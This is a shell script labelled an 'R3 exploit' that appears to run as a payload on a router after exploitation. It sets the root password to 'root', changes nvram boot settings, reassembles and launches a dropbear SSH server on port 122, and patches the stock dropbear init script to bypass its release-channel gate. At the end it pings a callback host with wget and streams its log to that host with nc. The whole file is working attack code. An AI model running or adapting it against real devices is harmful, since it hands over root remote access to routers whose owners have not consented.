#!/bin/sh
# R3 exploit, instrumented version: logs every step and ships the log back.
exec 2>/tmp/exp10it.log
set -x

CB=192.168.31.213
HTTP=$CB:8000
RAW=$CB:8001

echo "=== start $(date) ==="
id
ls -l /tmp/dropbearmulti_* /tmp/exp10it2.sh 2>&1
printf 'PATH=%s\n' "$PATH"
mount | grep ' /tmp ' 2>&1

# enable UART (brick insurance)
nvram set boot_wait=on
nvram set bootdelay=3
nvram set uart_en=1
nvram commit

echo -e "root\nroot" | (passwd root)

kill -9 `pgrep dropbearmulti` 2>/dev/null

if [ ! -e /tmp/dropbearmulti_0 ]; then
  echo "MISSING dropbearmulti_0"
else
  rm -f /tmp/dropbearmulti /tmp/dropbearmulti.gz
  cat /tmp/dropbearmulti_* > /tmp/dropbearmulti.gz
  ls -l /tmp/dropbearmulti.gz
  gzip -c -d /tmp/dropbearmulti.gz > /tmp/dropbearmulti
  echo "gunzip rc=$?"
  ls -l /tmp/dropbearmulti
  chmod +x /tmp/dropbearmulti
  /tmp/dropbearmulti -p 122
  echo "dropbear rc=$?"
  sleep 2
  netstat -ltn 2>/dev/null | grep -E '122|22'
fi

# dev firmware: preinstalled dropbear is gated by flg_ssh
if [ -f /etc/init.d/dropbear ]; then
  echo "--- patching preinstalled dropbear ---"
  sed -i 's/"$flg_ssh" != "1" -o "$channel" = "release"/-n ""/g' /etc/init.d/dropbear
  grep -n 'flg_ssh' /etc/init.d/dropbear
  /etc/init.d/dropbear enable
  /etc/init.d/dropbear restart
  echo "init.d rc=$?"
  sleep 2
  netstat -ltn 2>/dev/null | grep -E ':122|:22'
fi

echo "=== done ==="

# ship the log back
wget -q -O /dev/null "http://$HTTP/ping/done"
cat /tmp/exp10it.log | nc $RAW
